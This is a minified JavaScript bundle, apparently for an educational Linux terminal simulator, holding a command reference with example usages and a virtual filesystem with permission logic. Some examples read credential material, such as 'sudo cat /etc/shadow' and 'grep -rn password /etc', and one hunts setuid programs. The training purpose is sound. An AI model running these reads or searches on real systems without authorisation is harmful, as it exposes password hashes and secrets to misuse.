var ss=Object.defineProperty;var Nt=(e,t,o)=>()=>{if(o)throw o[0];try{return e&&(t=e(e=0)),t}catch(n){throw o=[n],n}};var Oo=(e,t)=>{for(var o in t)ss(e,o,{get:t[o],enumerable:!0})};function hs(e){for(let t=0;t<e.length;t++)if(e[t]==="|"&&!(e[t-1]===" "&&e[t+1]===" "))return t;return e.length}var qt,cs,ke,Fo,Lt=Nt(()=>{qt=["Getting around","Files and folders","Reading files","Editing","Searching","Text processing","Permissions and users","Processes and jobs","Shell and scripting","Archives","Packages","Network","System info","Help"],cs=String.raw`
#Getting around
pwd|print the folder you are in|pwd||pwd~Where am I?
cd|change folder|cd [folder]|..~go up one level;-~go back to the previous folder;~~go to your home folder|cd /var/log~Go to an absolute path;cd ..~Go up one level;cd -~Jump back to where you were;cd~Go home
ls|list folder contents|ls [option]... [file]...|-l~long listing: permissions, owner, size and date;-a~include hidden files (names that start with a dot);-A~like -a, but leave out . and ..;-h~with -l, show sizes like 2.1K and 4M;-t~newest first;-S~largest first;-r~reverse the order;-R~list subfolders too;-d~list the folder itself, not its contents;-1~one name per line;-i~show inode numbers;-F~mark folders with / and programs with *|ls -la~Everything, with details;ls -lhS /var/log~Largest log files first;ls -lt~Most recently changed first;ls -d */~Only the folders here
tree|show a folder as a tree|tree [option]... [folder]|-L N~go only N levels deep;-a~include hidden files;-d~folders only;-p~show permissions|tree -L 2 /etc~Two levels of /etc
pushd|go to a folder and remember this one|pushd folder||pushd /etc~Go to /etc, remember here
popd|return to the folder pushd remembered|popd||popd~Go back
dirs|show the remembered folders|dirs||dirs~List the stack
realpath|print the full path of a file|realpath file...||realpath notes.txt~Full path, with links followed
readlink|show where a symbolic link points|readlink [option] link|-f~follow every link and print the final path|readlink -f /bin/sh~The real file behind a link
basename|strip the folder part from a path|basename path [suffix]||basename /var/log/syslog~Prints syslog;basename report.txt .txt~Prints report
dirname|strip the file name from a path|dirname path||dirname /var/log/syslog~Prints /var/log
clear|clear the screen|clear||clear~Same as pressing Ctrl+L
#Files and folders
touch|create an empty file or update its time|touch [option]... file...|-c~do not create the file;-d DATE~use DATE instead of now|touch notes.txt~Create an empty file;touch a.txt b.txt~Create two at once
mkdir|make folders|mkdir [option]... folder...|-p~create parent folders too, and do not complain if they exist;-v~say what was created;-m MODE~set permissions, like chmod|mkdir reports~Make one folder;mkdir -p case/{logs,images}~Make a whole structure at once
rmdir|remove empty folders|rmdir folder...|-v~say what was removed|rmdir old~Works only if old is empty
cp|copy files and folders|cp [option]... source... destination|-r~copy folders and everything in them;-i~ask before overwriting;-n~never overwrite;-p~keep permissions, owner and time;-a~archive: -r and -p together;-v~say what is being copied|cp a.txt b.txt~Copy a file;cp -r site site.bak~Copy a folder;cp *.log /tmp/~Copy many files into a folder
mv|move or rename files and folders|mv [option]... source... destination|-i~ask before overwriting;-n~never overwrite;-v~say what is being moved|mv draft.txt final.txt~Rename;mv *.png images/~Move many files into a folder
rm|remove files and folders for good|rm [option]... file...|-r~remove folders and everything in them;-i~ask before every removal;-f~never ask, ignore missing files;-v~say what was removed|rm old.txt~Delete a file. There is no recycle bin;rm -r tmp/~Delete a folder;rm -i *.txt~Ask about each one
ln|make links between files|ln [option]... target [link]|-s~make a symbolic link instead of a hard link;-f~replace an existing link|ln -s /var/log logs~A shortcut called logs;ln a.txt b.txt~A second name for the same data
stat|show everything about a file|stat [option]... file...|-c FORMAT~choose the output, for example %a for the octal mode|stat notes.txt~Size, times, owner and inode;stat -c '%a %n' *~Octal permissions for each file
file|work out what kind of file this is|file [option]... file...|-b~leave out the file name|file invoice.pdf~Looks at the contents, not the name
mktemp|make a temporary file with a safe name|mktemp [option]|-d~make a folder instead|tmp=$(mktemp)~Use it in a script
shred|overwrite a file so it is hard to recover|shred [option]... file...|-u~delete it afterwards;-v~show progress;-n N~overwrite N times|shred -u secret.txt~Best on hard disks. SSDs may keep old copies
#Reading files
cat|print files|cat [option]... [file]...|-n~number every line;-b~number lines that are not blank;-A~show tabs, line ends and other hidden characters;-s~squeeze repeated blank lines|cat notes.txt~Print a file;cat a.txt b.txt > both.txt~Join two files
less|read a file one screen at a time|less [option]... [file]|-N~show line numbers|less /var/log/syslog~Space for next page, / to search, q to quit
more|read a file one screen at a time (older tool)|more file||more notes.txt~less can do more than more
head|print the first lines|head [option]... [file]...|-n N~print N lines instead of 10;-c N~print N bytes|head -n 5 users.csv~First five lines;head -3 users.csv~Short form
tail|print the last lines|tail [option]... [file]...|-n N~print N lines instead of 10;-n +N~start at line N;-f~keep watching for new lines|tail -n 20 auth.log~Last twenty lines;tail -f syslog~Follow a log live, Ctrl+C to stop
wc|count lines, words and bytes|wc [option]... [file]...|-l~lines only;-w~words only;-c~bytes only;-m~characters only|wc -l users.csv~How many lines?
nl|number the lines of a file|nl [file]...|-b a~number blank lines too|nl script.sh~Print with line numbers
tac|print a file from the last line to the first|tac [file]...||tac access.log | head~Newest entries first
rev|reverse every line|rev [file]...||echo abc | rev~Prints cba
fold|wrap long lines|fold [option]... [file]...|-w N~wrap at N columns;-s~break at spaces|fold -s -w 60 letter.txt~Wrap to 60 columns
diff|compare two files line by line|diff [option]... file1 file2|-u~unified format, as used by patches and Git;-y~side by side;-q~only say whether they differ;-i~ignore case;-w~ignore spaces|diff -u old.conf new.conf~What changed?
cmp|compare two files byte by byte|cmp file1 file2||cmp a.bin b.bin~Where is the first difference?
comm|compare two sorted files|comm [option]... file1 file2|-12~only lines in both;-23~only lines in the first|comm -12 a.txt b.txt~Lines that appear in both
strings|print the readable text inside any file|strings [option]... file|-n N~only runs of at least N characters|strings program | grep http~Look for addresses in a binary
xxd|show a file as hexadecimal|xxd [option]... [file]|-l N~stop after N bytes;-s N~skip N bytes;-p~plain hex only|xxd -l 16 photo.jpg~The first 16 bytes show the real file type
hexdump|show a file as hexadecimal|hexdump [option]... file|-C~hex and text side by side;-n N~only N bytes|hexdump -C -n 64 photo.jpg~The first 64 bytes
#Editing
nano|a simple text editor|nano [file]|^O~write the file;^X~exit;^K~cut a line;^U~paste it;^W~search;^G~help|nano notes.txt~The keys are listed at the bottom. ^ means Ctrl
vim|a powerful editor with separate modes|vim [file]|i~start typing before the cursor;Esc~back to normal mode;:w~save;:q~quit;:wq~save and quit;:q!~quit and lose changes;dd~delete a line;yy~copy a line;p~paste;u~undo;/text~search;gg and G~first and last line|vim notes.txt~Stuck? Press Esc, then type :q! and Enter
vi|the original vim, on almost every Unix system|vi [file]||vi /etc/hosts~Same keys as vim
#Searching
find|search for files by name, type, size, age or permission|find [folder]... [tests] [action]|-name PATTERN~match the name. Put the pattern in quotes;-iname PATTERN~the same, ignoring case;-type f~files only. d is folders, l is links;-size +10M~bigger than 10 megabytes;-mtime -1~changed in the last day;-perm -4000~has the setuid bit;-user NAME~owned by NAME;-empty~empty files and folders;-maxdepth N~go only N levels deep;! TEST~the opposite of a test;-exec CMD {} \;~run CMD on every match;-delete~delete every match|find . -name '*.conf'~Every .conf file below here;find /home -type f -size +5M~Large files;find / -perm -4000 2>/dev/null~Setuid programs, without the error noise;find . -name '*.tmp' -delete~Look first, then add -delete
locate|find files by name from a prebuilt index|locate [option]... pattern|-i~ignore case;-c~only count;-b~match the file name only|locate sshd_config~Instant, but only as fresh as the last updatedb
grep|print lines that match a pattern|grep [option]... pattern [file]...|-i~ignore case;-r~search folders;-n~show line numbers;-v~lines that do NOT match;-c~count matching lines;-l~only the file names;-w~whole words only;-o~only the part that matched;-E~extended patterns: + ? | ( );-F~plain text, no pattern;-A N~N lines after each match;-B N~N lines before;-C N~N lines around;-q~print nothing, just set the exit code;--include=GLOB~with -r, only these files|grep -i error syslog~Any case;grep -rn password /etc~Search a folder, with line numbers;grep -v '^#' config~Hide comment lines;grep -Eo '[0-9.]{7,15}' log~Pull out things that look like IP addresses
which|show which program a command runs|which command...||which python3~The first match in your PATH
whereis|find a program and its manual|whereis command...||whereis ls~Program and manual page
xargs|turn input into arguments for a command|xargs [option]... [command]|-n N~at most N arguments each time;-I {}~put each line where {} is;-0~read names from find -print0;-t~show each command|find . -name '*.log' | xargs wc -l~Count lines in every match;cat hosts | xargs -I {} ping -c 1 {}~One command for each line
#Text processing
sort|sort lines|sort [option]... [file]...|-n~by number;-r~reverse;-u~remove duplicates;-h~understand sizes like 2K and 1G;-k N~by field N;-t CHAR~fields are separated by CHAR;-V~version and IP address order|sort -n sizes.txt~10 comes after 9;sort -t: -k3 -n /etc/passwd~By user ID;du -h * | sort -h~By size
uniq|collapse repeated neighbouring lines|uniq [option]... [file]|-c~count how many;-d~only repeated lines;-u~only lines that appear once;-i~ignore case|sort names | uniq -c | sort -rn~The classic top list. Always sort first
cut|print parts of each line|cut option... [file]...|-d CHAR~the character between fields;-f LIST~which fields, for example 1,3 or 2-;-c LIST~which characters|cut -d: -f1 /etc/passwd~Every user name;cut -c1-15 syslog~The first 15 characters
tr|swap or delete characters|tr [option]... set1 [set2]|-d~delete the characters in set1;-s~squeeze repeats into one;-c~everything except set1|tr a-z A-Z < notes.txt~To upper case;tr -d '\r' < dos.txt > unix.txt~Fix Windows line ends;tr -s ' '~Squeeze spaces
paste|join files side by side|paste [option]... file...|-d CHAR~use CHAR between columns;-s~one file per line|paste -d, names.txt ages.txt~Build a CSV
tee|write to a file and the screen|tee [option]... file...|-a~add to the file instead of replacing it|make | tee build.log~See it and save it;echo x | sudo tee -a /etc/hosts~Write a protected file
column|line text up in columns|column [option]... [file]|-t~make a table;-s CHAR~fields are separated by CHAR|column -t -s, users.csv~Read a CSV comfortably
sed|edit text as it flows past|sed [option]... 'script' [file]...|s/old/new/~replace the first match on each line;s/old/new/g~replace every match;Nd~delete line N;/text/d~delete matching lines;-n 'Np'~print only line N;-i~change the file itself;-E~extended patterns|sed 's/http/https/g' links.txt~Print with replacements;sed -n '10,20p' app.log~Lines 10 to 20;sed -i 's/8080/80/' app.conf~Change the file
awk|work with columns and totals|awk [option]... 'pattern { action }' [file]...|$1 $2 ... $NF~the first, second and last field;NR~line number;-F CHAR~fields are separated by CHAR;BEGIN END~run before the first or after the last line|awk '{print $1, $3}' data~Two columns;awk -F: '$3 >= 1000 {print $1}' /etc/passwd~Rows that pass a test;awk '{s+=$5} END {print s}' sizes~Add up a column
base64|encode data as plain letters, or decode it|base64 [option]... [file]|-d~decode;-w 0~do not wrap lines|echo hello | base64~Encoding is not encryption;echo aGVsbG8K | base64 -d~Anyone can decode it
md5sum|print an MD5 checksum|md5sum [option]... [file]...|-c FILE~check files against a list|md5sum a.iso~Fine for spotting accidents, broken for security
sha1sum|print a SHA-1 checksum|sha1sum [file]...|-c FILE~check files against a list|sha1sum a.iso~Also broken for security. Prefer SHA-256
sha256sum|print a SHA-256 checksum|sha256sum [option]... [file]...|-c FILE~check files against a list|sha256sum tool.tar.gz~Compare it with the one the publisher lists;sha256sum -c SHA256SUMS~Check a whole list
#Permissions and users
chmod|change permissions|chmod [option]... mode file...|-R~include everything inside a folder;-v~say what changed|chmod 640 report.txt~rw- r-- --- in numbers: r=4 w=2 x=1;chmod +x run.sh~Let everyone run it;chmod go-w shared.txt~Take write away from group and others;chmod u=rwx,go=rx run.sh~Set exactly
chown|change the owner|chown [option]... owner[:group] file...|-R~include everything inside a folder|sudo chown www-data:www-data index.html~Owner and group. Needs root
chgrp|change the group|chgrp [option]... group file...|-R~include everything inside a folder|chgrp analysts report.txt~You must belong to the group
umask|show or set the permissions new files lose|umask [mask]|-S~show it with letters|umask 027~New files: 640. New folders: 750
whoami|print your user name|whoami||whoami~Who is this shell running as?
id|print user and group IDs|id [option]... [user]|-u~user ID only;-n~names instead of numbers;-G~all group IDs|id~The first thing to run on a new machine;id ops~Look at someone else
groups|print the groups a user is in|groups [user]||groups~Your groups
sudo|run a command as another user, normally root|sudo [option]... command|-l~list what you may run;-i~open a root shell;-u USER~run as USER;-k~forget the saved password|sudo cat /etc/shadow~One command as root;sudo -l~What am I allowed to do?;sudo !!~Run the last command again with sudo
su|switch to another user|su [-] [user]|-~start a full login shell|su - ops~Become ops. Asks for the password of ops
passwd|change a password|passwd [user]||passwd~Change your own
who|show who is logged in|who||who~Users and where they came from
w|show who is logged in and what they are doing|w||w~More detail than who
last|show recent logins|last||last~Useful in an investigation
#Processes and jobs
ps|list processes|ps [option]...|aux~every process, with CPU and memory;-ef~every process, with its parent (PPID);-u USER~only one user;--sort=-%cpu~busiest first|ps aux~Everything that is running;ps aux --sort=-%cpu | head -5~The busiest five;ps -ef | grep ssh~Find one by name
pstree|show processes as a tree|pstree [option]|-p~show process IDs|pstree -p~Who started what
top|watch processes live|top|q~quit;M~sort by memory;P~sort by CPU;k~kill a process|top~Press q to leave
kill|send a signal to a process|kill [-signal] pid...|-15~TERM: please stop. This is the default;-9~KILL: stop now, no clean-up;-l~list the signals|kill 4120~Ask politely first;kill -9 4120~Only if that fails;kill %1~Kill background job 1
pkill|kill processes by name|pkill [-signal] [option]... pattern|-f~match the whole command line;-u USER~only that user|pkill -f sync.sh~Match a script name
killall|kill every process with this exact name|killall [-signal] name||killall sleep~All of them
pgrep|find process IDs by name|pgrep [option]... pattern|-a~show the command line;-f~match the whole command line;-u USER~only that user|pgrep -a nginx~IDs and commands
jobs|list the jobs of this shell|jobs [option]|-l~show process IDs|jobs~Running and stopped jobs
fg|bring a job to the front|fg [%job]||fg %1~Job 1 takes over the terminal
bg|let a stopped job continue in the background|bg [%job]||bg~After Ctrl+Z
wait|wait for background jobs to finish|wait||wait~Useful in scripts
nohup|keep a command running after you log out|nohup command||nohup ./long.sh &~Output goes to nohup.out
nice|start a command with lower priority|nice [-n N] command|-n N~from 0 to 19. Higher is nicer to others|nice -n 10 ./backup.sh~Do not slow everyone down
renice|change the priority of a running process|renice -n N -p pid||renice -n 15 -p 4120~Lower it later
sleep|wait|sleep number[smhd]||sleep 5~Five seconds;sleep 300 &~A harmless background job to practise with
time|measure how long a command takes|time command||time find / -name '*.conf'~Real time and CPU time
timeout|stop a command after a time limit|timeout duration command||timeout 5 ping web01~Give up after 5 seconds
watch|run a command again and again|watch [-n N] command|-n N~every N seconds|watch -n 1 date~Ctrl+C to stop
#Shell and scripting
echo|print text|echo [option]... [text]...|-n~no new line at the end;-e~understand \n and \t|echo "Hello, $USER"~Double quotes expand variables;echo '$USER'~Single quotes do not
printf|print text in an exact format|printf format [value]...|%s~text;%d~whole number;%-10s~pad to 10 columns|printf '%-10s %5d\n' logs 42~Neat columns
export|give a variable to the programs you start|export NAME[=value]||export EDITOR=vim~Child programs can now see it;export PATH="$HOME/bin:$PATH"~Add a folder to the search path
env|print the environment, or run with a changed one|env [NAME=value]... [command]||env | sort~Every exported variable
printenv|print one exported variable|printenv [name]...||printenv HOME~Prints your home folder
set|show every shell variable|set||set | less~A long list
unset|remove a variable|unset name||unset DEBUG~It is gone
alias|make a short name for a command|alias [name='command']||alias ll='ls -la'~Put it in ~/.bashrc to keep it;alias~List them
unalias|remove an alias|unalias name||unalias ll~Remove one
source|run a file in this shell|source file||source ~/.bashrc~Load changes without logging in again
history|show the commands you have typed|history [n]|-c~clear it|history 20~The last twenty;!42~Run number 42 again
type|say what kind of command this is|type name...|-a~show every match|type cd ls ll~Builtin, program or alias?
read|read a line into a variable|read [option]... name|-p TEXT~show TEXT first;-s~do not show what is typed|read -p 'Name: ' name~Ask a question in a script
test|check a condition. Also written as [ ]|test expression|-f FILE~is a file;-d FILE~is a folder;-r -w -x~may I read, write, run it?;-z TEXT~is empty;A = B~the same text;A -gt B~greater number. Also -lt -eq -ne|if [ -f notes.txt ]; then echo yes; fi~Spaces inside [ ] are required
seq|print a range of numbers|seq [first [step]] last|-w~equal width|seq 1 5~1 to 5;for i in $(seq 3); do echo $i; done~Use it in a loop
true|do nothing, successfully|true||true; echo $?~Prints 0
false|do nothing, unsuccessfully|false||false; echo $?~Prints 1
bash|run a script, or start a new shell|bash [option]... [script [argument]...]|-x~print every command before it runs;-e~stop at the first error;-n~only check the syntax;-c~run the text that follows|bash backup.sh~Run a script, even if it is not executable;bash -x backup.sh~Find out where a script goes wrong;bash -c 'echo $HOME'~Run one line
exit|leave the shell or script|exit [code]||exit 1~Tell the caller that something failed
yes|print a word forever|yes [text]||yes | head -3~Stop it with Ctrl+C
#Archives
tar|pack many files into one, or unpack them|tar [option]... [-f archive] [file]...|-c~create;-x~extract;-t~list;-f FILE~the archive file. Must come last in the group;-z~compress with gzip;-v~show each file;-C DIR~work in DIR;--exclude=GLOB~leave files out|tar -czf site.tar.gz site/~Create, zip, file;tar -tzf site.tar.gz~Look before you unpack;tar -xzf site.tar.gz -C /tmp~Extract into /tmp
gzip|compress one file|gzip [option]... file...|-k~keep the original;-d~decompress;-c~write to the screen;-v~show how much was saved|gzip -k app.log~Makes app.log.gz
gunzip|decompress a .gz file|gunzip [option]... file.gz...|-k~keep the original|gunzip app.log.gz~Back to app.log
zcat|print a .gz file without unpacking it|zcat file.gz...||zcat syslog.2.gz | grep error~Search old logs
zip|make a .zip file|zip [option]... archive file...|-r~include folders|zip -r site.zip site/~Easy to share with Windows users
unzip|unpack a .zip file|unzip [option]... archive|-l~only list;-d DIR~unpack into DIR|unzip -l site.zip~Look first
#Packages
apt|install and manage software on Debian and Ubuntu|apt command [package]...|update~refresh the list of packages;search WORD~look for a package;show NAME~details;install NAME~install it;remove NAME~remove it;list --installed~what is installed;upgrade~upgrade everything|sudo apt update~Always first;sudo apt install tree~Then install
dpkg|the lower-level package tool under apt|dpkg option...|-l~list installed packages;-S FILE~which package owns FILE|dpkg -S /usr/bin/tree~Where did this come from?
#Network
ip|show addresses, routes and links|ip object|addr~addresses, short form: ip a;route~routes, short form: ip r;link~network cards;-br~brief output|ip a~What is my address?;ip r~Where is the gateway?
ping|check that a host answers|ping [option]... host|-c N~stop after N packets|ping -c 4 files01~Four packets, then statistics
ss|show sockets and listening ports|ss [option]...|-t~TCP;-u~UDP;-l~listening only;-n~numbers instead of names;-p~which program. Needs root|ss -tuln~Which ports are open?;sudo ss -tulpn~And which program owns them?
curl|send a web request and print the answer|curl [option]... url|-I~headers only;-i~headers and body;-o FILE~save as FILE;-O~save under its own name;-L~follow redirects;-s~quiet;-v~show the whole conversation;-H LINE~add a header;-d DATA~send DATA with POST|curl -I http://intranet.harbourline.lab/~Just the headers
wget|download a file|wget [option]... url|-O FILE~save as FILE;-q~quiet;-P DIR~save in DIR|wget http://intranet.harbourline.lab/tools/checklist.txt~Save it here
dig|look up a name in DNS|dig [option] name|+short~only the answer|dig +short files01.harbourline.lab~Just the address
host|a simple DNS lookup|host name||host files01.harbourline.lab~Name to address
nslookup|DNS lookup, also found on Windows|nslookup name||nslookup files01.harbourline.lab~Name to address
traceroute|show the path to a host|traceroute host||traceroute files01~Each hop on the way
ssh|open a shell on another computer|ssh [option]... [user@]host [command]|-p PORT~another port;-i KEY~use this private key|ssh learner@backup01~Log in. Type exit to come back;ssh learner@backup01 uptime~Run one command
scp|copy files over ssh|scp [option]... source destination|-r~copy folders;-P PORT~another port|scp notes.txt learner@backup01:~To the other computer;scp learner@backup01:notes.txt .~And back
#System info
uname|show the kernel and system|uname [option]|-a~everything;-r~kernel version|uname -a~Which system is this?
hostname|show the name of this computer|hostname [option]|-I~show its IP addresses|hostname~Which machine am I on?
uptime|show how long the system has been running|uptime||uptime~Also shows the load
date|print the date and time|date [option] [+format]|+%F~2026-11-18;+%T~09:14:02;-u~UTC;-d TEXT~another date|date +%F~A good start for a file name
cal|show a calendar|cal [month] [year]|-y~the whole year|cal~This month;cal 12 2026~December 2026;cal -y~All of this year
df|show free space on every disk|df [option]...|-h~sizes like 12G;-T~file system type|df -h~Is the disk full?
du|show how much space files use|du [option]... [file]...|-s~only the total;-h~sizes like 4.0K;-a~files as well as folders;--max-depth=N~go only N levels|du -sh *~Size of everything here;du -h /var | sort -h | tail~What is filling the disk?
free|show memory use|free [option]|-h~sizes like 3.8Gi|free -h~Look at the available column
lsblk|list disks and partitions|lsblk||lsblk~Disks and where they are mounted
lscpu|describe the processor|lscpu||lscpu~Cores, threads and caches
#Help
man|read the manual|man [option] page|-k WORD~search all the descriptions|man ls~q to quit, / to search;man -k password~Which commands deal with passwords?
apropos|search the manual descriptions|apropos word||apropos copy~Same as man -k
whatis|show one line about a command|whatis command...||whatis grep tar~A quick reminder
help|show help for the shell itself|help||help~Commands built into the shell
updatedb|refresh the index that locate uses|updatedb||sudo updatedb~Then try locate again
`,ke={},Fo="";for(let e of cs.trim().split(`
`)){if(e[0]==="#"){Fo=e.slice(1);continue}let t=e.split("|"),[o,n,s]=t,r=t.slice(3).join("|"),a=hs(r),l=r.slice(0,a),d=r.slice(a+1),c=h=>h?h.split(new RegExp("(?<=~[^;]*);(?=[^;]*~)")).map(p=>{let u=p.startsWith("~~")?1:p.indexOf("~",p[0]==="~"?1:0);return[p.slice(0,u),p.slice(u+1)]}):[];ke[o]={cat:Fo,sum:n,syn:s,opts:c(l),ex:c(d),sec:["apt","dpkg","ip","ss","ping","sudo","updatedb","traceroute"].includes(o)?8:1}}});function ce(e,t="/"){let o=e.startsWith("/")?e:t+"/"+e,n=[];for(let s of o.split("/"))!s||s==="."||(s===".."?n.pop():n.push(s));return"/"+n.join("/")}function us(e,t){let o=r=>r.replace(/^\.+/,"").toLowerCase(),n=o(e),s=o(t);return n<s?-1:n>s?1:e<t?-1:e>t?1:0}function Ce(e){let t=e.mode,o=(n,s,r,a,l)=>(n?"r":"-")+(s?"w":"-")+(a?r?l:l.toUpperCase():r?"x":"-");return{d:"d",l:"l",f:"-"}[e.t]+o(t&256,t&128,t&64,t&2048,"s")+o(t&32,t&16,t&8,t&1024,"s")+o(t&4,t&2,t&1,t&512,"t")}var ne,zo,ps,Ye,xe,de,pt,St,Ne=Nt(()=>{ne=class e extends Error{constructor(t,o){super(e.text[t]||t),this.code=t,this.path=o}};ne.text={ENOENT:"No such file or directory",EACCES:"Permission denied",ENOTDIR:"Not a directory",EISDIR:"Is a directory",EEXIST:"File exists",ENOTEMPTY:"Directory not empty",EPERM:"Operation not permitted",ELOOP:"Too many levels of symbolic links"};zo=new TextEncoder,ps=e=>e.bin?e.data.length:zo.encode(e.data).length,Ye=e=>e.bin?Uint8Array.from(e.data,t=>t.charCodeAt(0)&255):zo.encode(e.data);xe=e=>{let t=e.lastIndexOf("/");return t<=0?"/":e.slice(0,t)},de=e=>e.slice(e.lastIndexOf("/")+1)||"/",pt=class{constructor({now:t=()=>Date.now()}={}){this.now=t,this.ino=131072,this.umask=18,this.listeners=new Set,this.root=this.node("d",{mode:493}),this.quiet=!1}node(t,o={}){let n={t,ino:this.ino++,mode:o.mode??(t==="d"?493:420),u:o.u??"root",g:o.g??o.u??"root",m:o.m??this.now()};return t==="d"&&(n.c=new Map),t==="f"&&(n.data=o.data??"",n.bin=!!o.bin,n.links=1),t==="l"&&(n.target=o.target,n.mode=511),n}on(t){return this.listeners.add(t),()=>this.listeners.delete(t)}changed(t,o){if(!this.quiet)for(let n of[...this.listeners])n(t,o)}can(t,o,n){if(!n||n.name==="root")return o!=="x"||t.t==="d"||(t.mode&73)!==0;let s={r:4,w:2,x:1}[o],r=t.u===n.name?6:n.groups.includes(t.g)?3:0;return(t.mode>>r&s)!==0}walk(t,{follow:o=!0,who:n=null,depth:s=0}={}){if(s>20)throw new ne("ELOOP",t);let r=t.split("/").filter(Boolean),a=this.root,l="";for(let d=0;d<r.length;d++){if(a.t!=="d")throw new ne("ENOTDIR",t);if(!this.can(a,"x",n))throw new ne("EACCES",t);let c=a.c.get(r[d]);if(!c)throw new ne("ENOENT",t);if(c.t==="l"&&(o||d<r.length-1)){let h=ce(c.target,l||"/"),p=r.slice(d+1).join("/");return this.walk(p?h+"/"+p:h,{follow:o,who:n,depth:s+1})}a=c,l+="/"+r[d]}return{node:a,path:l||"/"}}get(t,o){return this.walk(t,o).node}real(t,o){return this.walk(t,o).path}tryGet(t,o){try{return this.get(t,o)}catch{return null}}exists(t){return!!this.tryGet(t)}list(t,o){let n=this.get(t,{who:o});if(n.t!=="d")throw new ne("ENOTDIR",t);if(!this.can(n,"r",o))throw new ne("EACCES",t);return[...n.c.entries()].sort((s,r)=>us(s[0],r[0]))}read(t,o){let n=this.get(t,{who:o});if(n.t==="d")throw new ne("EISDIR",t);if(!this.can(n,"r",o))throw new ne("EACCES",t);return n.dyn?n.dyn():n.data}parentOf(t,o){let{node:n,path:s}=this.walk(xe(t),{who:o});if(n.t!=="d")throw new ne("ENOTDIR",t);if(!this.can(n,"w",o)||!this.can(n,"x",o))throw new ne("EACCES",t);return{dir:n,dirPath:s,name:de(t)}}sticky(t,o,n){if(t.mode&512&&n&&n.name!=="root"&&o.u!==n.name&&t.u!==n.name)throw new ne("EPERM")}write(t,o,n,{append:s=!1,bin:r=!1,mode:a,m:l}={}){let d=null;try{d=this.get(t,{who:n})}catch(c){if(c.code!=="ENOENT")throw c}if(d){if(d.t==="d")throw new ne("EISDIR",t);if(!this.can(d,"w",n))throw new ne("EACCES",t);d.data=s?d.data+o:o,d.bin=s?d.bin||/\x00/.test(o):r||/\x00/.test(o),d.m=l??this.now(),delete d.dyn}else{let{dir:c,name:h}=this.parentOf(t,n);d=this.node("f",{data:o,bin:r||/\x00/.test(o),mode:a??438&~this.umask,u:n?.name??"root",g:c.mode&1024?c.g:n?.group??"root",m:l}),c.c.set(h,d),c.m=this.now()}return this.changed("write",t),d}mkdir(t,o,{parents:n=!1,mode:s}={}){if(t==="/"||this.tryGet(t)){if(n&&this.tryGet(t)?.t==="d")return[];throw new ne("EEXIST",t)}let r=[];n&&!this.exists(xe(t))&&r.push(...this.mkdir(xe(t),o,{parents:n}));let{dir:a,name:l}=this.parentOf(t,o);return a.c.set(l,this.node("d",{mode:(s??511&~this.umask)|a.mode&1024,u:o?.name??"root",g:a.mode&1024?a.g:o?.group??"root"})),a.m=this.now(),this.changed("mkdir",t),[...r,t]}remove(t,o,{recursive:n=!1}={}){let s=this.get(t,{who:o,follow:!1});if(s.t==="d"&&!n)throw new ne("EISDIR",t);let{dir:r,name:a}=this.parentOf(t,o);if(this.sticky(r,s,o),s.t==="d"&&s.c.size&&!this.can(s,"w",o))throw new ne("EACCES",t);r.c.delete(a),r.m=this.now(),s.links&&s.links--,this.changed("remove",t)}rmdir(t,o){let n=this.get(t,{who:o,follow:!1});if(n.t!=="d")throw new ne("ENOTDIR",t);if(n.c.size)throw new ne("ENOTEMPTY",t);let{dir:s,name:r}=this.parentOf(t,o);s.c.delete(r),this.changed("remove",t)}clone(t,o,n){let s=n?{mode:t.mode,u:t.u,g:t.g,m:t.m}:{mode:t.mode&511&~this.umask,u:o?.name??t.u,g:o?.group??t.g};if(t.t==="l")return this.node("l",{...s,target:t.target});if(t.t==="f"){if(!this.can(t,"r",o))throw new ne("EACCES");return this.node("f",{...s,data:t.dyn?t.dyn():t.data,bin:t.bin})}let r=this.node("d",s);for(let[a,l]of t.c)r.c.set(a,this.clone(l,o,n));return r}copy(t,o,n,s=!1){let r=this.get(t,{who:n}),a=this.clone(r,n,s),l=this.tryGet(o,{who:n});if(l&&l.t==="f"&&r.t==="f"){if(!this.can(l,"w",n))throw new ne("EACCES",o);l.data=a.data,l.bin=a.bin,l.m=s?r.m:this.now()}else{let{dir:d,name:c}=this.parentOf(o,n);d.c.set(c,a),d.m=this.now()}this.changed("write",o)}move(t,o,n){let s=this.get(t,{who:n,follow:!1}),r=this.parentOf(t,n),a=this.parentOf(o,n);this.sticky(r.dir,s,n),r.dir.c.delete(r.name),a.dir.c.set(a.name,s),r.dir.m=a.dir.m=this.now(),this.changed("move",o)}link(t,o,n,{hard:s=!1}={}){if(this.tryGet(o,{follow:!1}))throw new ne("EEXIST",o);let{dir:r,name:a}=this.parentOf(o,n);if(s){let l=this.get(t,{who:n});if(l.t==="d")throw new ne("EPERM",t);l.links++,r.c.set(a,l)}else r.c.set(a,this.node("l",{target:t,u:n?.name,g:n?.group}));this.changed("write",o)}chmod(t,o,n){let s=this.get(t,{who:n});if(n&&n.name!=="root"&&s.u!==n.name)throw new ne("EPERM",t);s.mode=o,this.changed("meta",t)}chown(t,o,n,s){let r=this.get(t,{who:s});if(s&&s.name!=="root"&&(o&&o!==r.u||r.u!==s.name||n&&!s.groups.includes(n)))throw new ne("EPERM",t);o&&(r.u=o),n&&(r.g=n),this.changed("meta",t)}put(t,{type:o="f",data:n="",bin:s=!1,mode:r,owner:a="root",group:l,mtime:d,target:c,dyn:h}={}){this.quiet=!0;let p=t.split("/").filter(Boolean),u=this.root;p.slice(0,-1).forEach(g=>{let y=u.c.get(g);y||(y=this.node("d",{u:u.u,g:u.g,mode:493,m:d}),u.c.set(g,y)),u=y});let m=p.at(-1),f=u.c.get(m),w={data:n,bin:s,mode:r,u:a,g:l??a,m:d,target:c};if(o==="d"&&f?.t==="d")r!=null&&(f.mode=r),f.u=a,f.g=l??a,d&&(f.m=d);else{let g=this.node(o,w);h&&(g.dyn=h),u.c.set(m,g)}return this.quiet=!1,u.c.get(m)}size(t){return t.t==="d"?4096:t.t==="l"?t.target.length:t.dyn?t.dyn().length:ps(t)}*descend(t,o,n=0,s){let r=this.get(t,{who:o,follow:!1});if(yield{path:t,node:r,depth:n},r.t==="d"){if(!this.can(r,"r",o)||!this.can(r,"x",o)){s?.(t);return}for(let[a]of this.list(t,o))yield*this.descend(t==="/"?"/"+a:t+"/"+a,o,n+1,s)}}};St=e=>e.mode>511?e.mode.toString(8).padStart(4,"0"):e.mode.toString(8).padStart(3,"0")});var 